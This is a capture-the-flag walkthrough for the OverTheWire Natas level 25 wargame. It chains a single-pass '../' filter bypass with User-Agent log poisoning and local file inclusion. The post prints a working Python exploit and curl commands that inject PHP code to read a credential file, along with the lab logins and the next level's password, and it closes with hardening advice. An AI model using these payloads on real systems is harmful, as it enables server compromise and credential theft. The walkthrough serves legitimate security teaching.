---
title: "OverTheWire Natas — Level 24 → 25"
description: "A step by step tutorial for OverTheWire Natas Level 24 → 25 — Python-only exploit!"
pubDate: "2024-04-27"
slug: "overTheWire-Natas-Level-24-to-25"
category: "Web"
series: "natas"
seriesOrder: 25
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "lfi-rfi", "http"]
officialUrl: "https://overthewire.org/wargames/natas/natas25.html"
comments: true
readingTime: 6
---

## Login

URL: [http://natas25.natas.labs.overthewire.org](http://natas25.natas.labs.overthewire.org)  

Credentials: **natas25:ckELKUWZUfpOv6uxS6M7lXBpBssJZ4Ws**

```bash
# Quick check:
curl -u natas25:ckELKUWZUfpOv6uxS6M7lXBpBssJZ4Ws \
  http://natas25.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-24-to-25/homepage.jpg)

---

## Task

Natas 25 presents a multilingual page backed by a `lang` query parameter (`?lang=en`, `?lang=de`) that pulls localized PHP snippets off disk. If you inspect the page's behavior and source code, two things stand out immediately: the language selector maps user input into a filesystem include path, and failed directory-traversal checks trigger a custom request logger. Those two behaviors look modest on their own, yet together they chain straight into remote code execution:

1. **Weak directory traversal filter** (`str_replace("../","",...)`)
2. **Log poisoning** via the `User-Agent` string

Goal: bypass the path sanitizer, force the application to write our PHP payload into a predictable session log file, and include that log file via Local File Inclusion (LFI) to read `/etc/natas_webpass/natas26`. Unlike `readfile()` or `file_get_contents()`, PHP's `include()` evaluates any valid PHP tags inside the included file—turning a plain-text log into executable server-side code.

---

## A little bit of Theory

Relevant source code:

```php
if (strstr($filename,"../")) {
    $filename = str_replace("../","",$filename);
}
...
$log = $log . " " . $_SERVER['HTTP_USER_AGENT'];
$fd = fopen("/var/www/natas/natas25/logs/natas25_" . session_id() . ".log","a");
fwrite($fd,$log);
```

Three separate PHP and HTTP behaviors make this chain tick:

* **Single-pass sanitization collapses back into `../`:** `str_replace("../", "", $filename)` scans the string once from left to right and deletes every literal `"../"` substring. It does *not* loop until clean, and it never calls `realpath()` to verify that the resolved target stays inside the `language/` directory. When we supply `"....//"`, `str_replace()` strips the middle `"../"` (bytes 2–4), leaving the outer `".."` and `"/"` sitting right next to each other—literally reconstructing `"../"`. Variants like `..././` behave identically because the inner `../` vanishes and the surrounding characters collapse into a fresh traversal segment.
* **Predictable per-session log sinks:** Every visitor receives a `PHPSESSID` cookie tied to PHP's session state, and `logRequest()` appends entries to `/var/www/natas/natas25/logs/natas25_<PHPSESSID>.log`. Because the filename embeds our own `session_id()`, we know the exact path on disk without guessing server timestamps, brute-forcing PIDs, or colliding with other players on the shared lab host. Importantly, `logRequest()` only fires when a traversal attempt triggers an error log—so a clean `GET /` won't record our `User-Agent`, whereas sending `lang=....//dummy` trips `strstr($filename, "../")` after sanitization (or the invalid-path handler) and persists the header to disk.
* **Raw header persistence and `include()` execution:** PHP populates `$_SERVER['HTTP_USER_AGENT']` directly from the raw HTTP request header without HTML-escaping or URL-encoding angle brackets. Meanwhile, PHP's `include()` and `require()` never inspect file extensions or MIME types. Even with `allow_url_include` disabled in `php.ini` (blocking remote HTTP includes), local inclusion still hands the `.log` file to the Zend lexer. The engine outputs log timestamps and client metadata verbatim until it encounters `<?php`, switches into PHP compilation mode until `?>`, and executes our code under the `natas25` service account—which has read permission on `/etc/natas_webpass/natas26`.

```text
[1] GET /                   ──► Server sets PHPSESSID=<sid>
[2] GET /?lang=....//dummy  ──► str_replace("....//") => "../dummy" (error!)
    User-Agent: <?php ...?>     logRequest() writes User-Agent to natas25_<sid>.log
[3] GET /?lang=....//logs/natas25_<sid>.log
                            ──► str_replace => "../logs/natas25_<sid>.log"
                            ──► include() executes PHP inside log ──► PW:...:PW
```

---

## Full Python Exploit

Steps:

1. Start a session → get `PHPSESSID`.
2. **Poison the log**: request with `User-Agent=<?php ... ?>` *and* a traversal param to force `logRequest()`.
3. Include the log file using `lang=....//logs/natas25_<PHPSESSID>.log`.
4. Our PHP executes and prints the password between `PW:...:PW`.

Using `requests.Session()` is doing real work here: it stores `PHPSESSID` automatically after step 1 and replays it on steps 2 and 3 so every request touches the exact same log file. Wrapping the output in `PW:...:PW` delimiters makes extraction trivial even when the log already contains noisy error prefixes from earlier lines. And if the relative `../logs/` hop doesn't line up with PHP's current working directory, the fallback repeats `....//` eight times to walk up to `/` and address `/var/www/natas/natas25/logs/natas25_<sid>.log` directly.

```python
#!/usr/bin/env python3
import re, requests

BASE = "http://natas25.natas.labs.overthewire.org/"
AUTH = ("natas25", "ckELKUWZUfpOv6uxS6M7lXBpBssJZ4Ws")

PAYLOAD = '<?php echo "PW:".file_get_contents("/etc/natas_webpass/natas26").":PW"; ?>'
MARKER = re.compile(r"PW:([A-Za-z0-9]{32}):PW")

with requests.Session() as s:
    s.auth = AUTH

    # Get PHPSESSID
    s.get(BASE)
    sid = s.cookies.get("PHPSESSID")
    print(f"[i] PHPSESSID = {sid}")

    # Poison log (must trigger traversal so logRequest() runs)
    s.get(BASE, params={"lang": "....//dummy"}, headers={"User-Agent": PAYLOAD})

    # Try sibling log include
    lang = f"....//logs/natas25_{sid}.log"
    r = s.get(BASE, params={"lang": lang})

    m = MARKER.search(r.text)
    if not m:
        # Fallback: absolute path with traversal hops
        hop = "....//" * 8
        lang = hop + f"var/www/natas/natas25/logs/natas25_{sid}.log"
        r = s.get(BASE, params={"lang": lang})
        m = MARKER.search(r.text)

    if not m:
        print(r.text[:800])
        raise SystemExit("[-] Password marker not found.")

    print(f"[+] natas26 password = {m.group(1)}")
```

Run:

```bash
python3 natas25_exploit.py
```

Example output:

```
[i] PHPSESSID = e1ci2h8fgj31acafb8ojeamj9f
[+] natas26 password = cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE
```

---

## Alternative Approach: Two-Shot `curl`

If you don't want to write a script, `curl` with a cookie jar handles the exact same chain in three commands. Passing `-A` lets you set an arbitrary `User-Agent` header without browser restrictions or Burp interception, and `-c` / `-b` mirror `requests.Session()` by persisting `PHPSESSID` across requests. Note that `-u` automatically encodes your `natas25` credentials into an `Authorization: Basic ...` header on every call, while `-s` suppresses progress meters so `awk` and `grep` only see clean HTTP output:

```bash
# 1. Grab PHPSESSID into cookies.txt
curl -s -u natas25:ckELKUWZUfpOv6uxS6M7lXBpBssJZ4Ws -c cookies.txt \
  "http://natas25.natas.labs.overthewire.org/" > /dev/null

# 2. Poison the session log via a deliberate traversal error
curl -s -u natas25:ckELKUWZUfpOv6uxS6M7lXBpBssJZ4Ws -b cookies.txt \
  -A '<?php echo "PW:".file_get_contents("/etc/natas_webpass/natas26").":PW"; ?>' \
  "http://natas25.natas.labs.overthewire.org/?lang=....//dummy" > /dev/null

# 3. Extract SID from cookies.txt and include the poisoned log
SID=$(awk '/PHPSESSID/ {print $7}' cookies.txt)
curl -s -u natas25:ckELKUWZUfpOv6uxS6M7lXBpBssJZ4Ws -b cookies.txt \
  "http://natas25.natas.labs.overthewire.org/?lang=....//logs/natas25_${SID}.log" \
  | grep -oE 'PW:[A-Za-z0-9]{32}:PW'
```

---

## Password

```
cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE
```

---

## Troubleshooting

* **Still no PW?**

  * Make sure the poison step used both **User-Agent** and `lang=....//dummy`. Without triggering the error path, `logRequest()` never writes your header to disk.
* **Markers don’t show up?**

  * Increase hop count (`....//` \* 12).
  * Verify the `sid` matches your current `PHPSESSID` cookie—if you forget to reuse the same session cookie, request 3 includes an empty or nonexistent log file.
* **Payload echoed literally (not executed)?**

  * You’re not including the log; check `lang` points at `logs/natas25_<sid>.log`. Also watch out for shell quoting if testing from bash: double quotes around `'<?php echo ... ?>'` let bash expand `$variables` inside PHP payloads unless wrapped in single quotes.
* **HTTP 500 or PHP parse error after a typo?**

  * Because `fopen(..., "a")` appends to the same log file for the lifetime of that `PHPSESSID`, a single syntax error in an earlier `User-Agent` (like a missing semicolon or unclosed quote) permanently breaks `include()` for that session. Even if you send a valid payload later, PHP parses the whole log from top to bottom and dies on the broken line. Drop your cookie and start with a fresh `PHPSESSID` instead of retrying against the broken log.

---

## Real-World Takeaway: Hardening Include Paths and Logs

LFI-to-log-poisoning still shows up in legacy PHP codebases, embedded admin panels, and misconfigured Nginx/Apache stacks where dynamic template loading meets user-controlled HTTP metadata. Even when `allow_url_include = Off` blocks remote file inclusion, any writable local file containing raw request headers—access logs, error logs, or PHP session files under `/tmp`—becomes an execution bridge. Three defensive controls eliminate this class of bugs:

* **Never pass user-controlled strings into `include()` or `require()`.** Map input keys through a strict server-side allowlist (for example, `$locales = ['en' => __DIR__ . '/lang/en.php'];`) and fall back to a hardcoded default on unknown keys. If dynamic filenames are unavoidable, resolve with `basename()` + `realpath()` and confirm the canonical path starts with the intended directory prefix rather than stripping `../` via `str_replace()`.
* **Treat log sinks as untrusted data and isolate them.** Strip or encode control characters and markup from HTTP headers (`User-Agent`, `Referer`, `X-Forwarded-For`) before writing logs, store log directories outside `open_basedir` where the web app has no read path for rendering, and enforce strict filesystem permissions.

---

**Boom 🎉** Pure Python `requests` exploit — no Burp needed. On to **natas26**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
